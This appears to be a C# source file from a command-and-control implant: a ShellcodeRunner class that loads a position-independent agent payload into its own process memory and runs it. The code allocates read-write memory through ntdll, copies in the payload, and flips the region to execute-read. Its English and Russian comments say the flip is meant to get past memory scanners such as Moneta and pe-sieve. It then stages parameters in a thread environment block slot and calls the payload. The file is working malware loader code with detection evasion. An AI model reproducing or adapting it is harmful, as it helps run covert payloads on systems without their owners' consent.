using System;
using System.Runtime.InteropServices;

namespace CSharpAgent
{
    internal static class ShellcodeRunner
    {
        internal static void RunPayload(byte[] bytes)
        {
            // DIAGNOSTIC popups on every inject step ([inj n]): a native crash in the stub
            // walk or the payload kills the process WITHOUT unwinding — no managed catch, no
            // [exit] popup — so the LAST caption a vanished run showed names the exact killer.
            // Addresses print as hex (Diag.Hex); the NtAllocateVirtualMemory NTSTATUS is now
            // captured and shown instead of silently discarded.

            // Detect native ARM64 at runtime so the correct execution stub is selected. IntPtr.Size
            // alone can't separate ARM64 from x64 (both 8), so we also check the system arch.

            NtdllApi ntdll;
            if(!NtdllApi.TryCreateNtdll(out ntdll))
                throw new InvalidOperationException("Failed to create Ntdll instance");

            Kernel32 k32;
            if(!Kernel32.TryCreateKernel32(out k32))
                throw new InvalidOperationException("Failed to create Kernel32 instance");

            NativeSystemInfo sysInfo = new NativeSystemInfo();
            k32.QueryNativeSystemInfo(ref sysInfo);
            bool isArm64 = sysInfo.Architecture == 12 && IntPtr.Size == 8;
            IntPtr tebAddress = PebWalker.GetTebAddress();
            if (tebAddress == IntPtr.Zero)
                throw new InvalidOperationException("GetTebAddress failed"); // D′: провал bootstrap → честный status 1, не AV
          
#if DEBUG
            Diag.Show("[inj 1] arch", (isArm64 ? "ARM64" : IntPtr.Size == 8 ? "x86_64" : "i386") +
                " — TEB stub "+ IntPtr.Size + " bytes, " + bytes.Length + " payload bytes");
#endif
            IntPtr pMemory = IntPtr.Zero;
            UIntPtr regionSize = (UIntPtr)bytes.Length;

#if DEBUG
            Diag.Show("[inj 5] alloc", "virtual memory — commit+reserve " + bytes.Length + " bytes RW");
#endif
            var nt = ntdll.AllocateMemory(
                new IntPtr(-1),
                ref pMemory,
                IntPtr.Zero,
                ref regionSize,
                0x1000 | 0x2000,
                0x04                // PAGE_READWRITE — НЕ RWX; исполнение включим после копирования (R9 §12.4)
            );
#if DEBUG
            Diag.Show("[inj 6] alloc result", "NTSTATUS 0x" + ((uint)nt).ToString("X8") +
                " — base " + Diag.Hex(pMemory) + ", region " + regionSize.ToUInt64() + " bytes");
#endif
            if (pMemory == IntPtr.Zero)
                throw new InvalidOperationException("memory allocation failed — NTSTATUS 0x" + ((uint)nt).ToString("X8"));

            Marshal.Copy(bytes, 0, pMemory, bytes.Length);

            // R9 §12.4 · RW→RX: после копирования payload регион переключается из RW в
            // PAGE_EXECUTE_READ — Moneta/pe-sieve ищут RWX-unbacked; RX выглядит как
            // обычная секция кода. PIC-агент не самомодифицируется — RX достаточен навсегда.
            // ChangeMemoryProtection — тот самый делегат, сохранённый в Стадии 1 как задел.
            uint previousProtect;
            if (!k32.ChangeMemoryProtection(pMemory, regionSize, 0x20 /* PAGE_EXECUTE_READ */, out previousProtect))
                throw new InvalidOperationException("RW→RX protection flip failed — memory protection change returned false");
#if DEBUG
            Diag.Show("[inj 5b] RW→RX", "PAGE_READWRITE → PAGE_EXECUTE_READ — Moneta-класс сканеры больше не видят RWX-маркер");
#endif

            if (isArm64)
                k32.SyncCodeCache(new IntPtr(-1), pMemory, (UIntPtr)bytes.Length);

            IntPtr parametersMemory = Marshal.AllocHGlobal(Marshal.SizeOf(typeof(Parameters)));
            Parameters parameters = new Parameters
            {
                InjectorVersion = uint.MaxValue,
                InjectorCompilationType = 100
            };
            Marshal.StructureToPtr(parameters, parametersMemory, false);

            int offset = (IntPtr.Size == 8) ? 0x50 : 0x28;
            // R8: слот (ActiveRpcHandle) одноразовый — читаем исходное значение ДО перезаписи
            // и восстановим на пути раннего возврата entry ([inj 9]; гл. 11 книги §11.4)
            IntPtr originalSlot = Marshal.ReadIntPtr(tebAddress, offset);
            Marshal.WriteIntPtr(tebAddress, offset, parametersMemory);
#if DEBUG
            Diag.Show("[inj 7] staged", "payload copied, parameters written to TEB+" +
                offset.ToString("X") + " (" + Diag.Hex(parametersMemory) + ") — handoff ready");
#endif

            var entry = (EntryDelegate)Marshal.GetDelegateForFunctionPointer(pMemory, typeof(EntryDelegate));
#if DEBUG
            Diag.Show("[inj 8] entry", "CALLING the PIC agent at " + Diag.Hex(pMemory) +
                " — this thread is the WS agent's from now on; if the process VANISHES after " +
                "this line, the payload crashed natively (no managed catch can fire)");
#endif
            entry(uint.MaxValue);
#if DEBUG
            Diag.Show("[inj 9] entry RETURNED", "unexpected — the PIC agent returned immediately " +
                "(early bail on this box?); the reply reports status 0 anyway");
#endif
            // R8: путь раннего возврата ([inj 9]) — восстановить одноразовый TEB-слот
            // (ActiveRpcHandle), затем освободить параметры (гл. 11 §11.4: слот одноразовый)
            Marshal.WriteIntPtr(tebAddress, offset, originalSlot);
            Marshal.FreeHGlobal(parametersMemory);
        }
    }
}
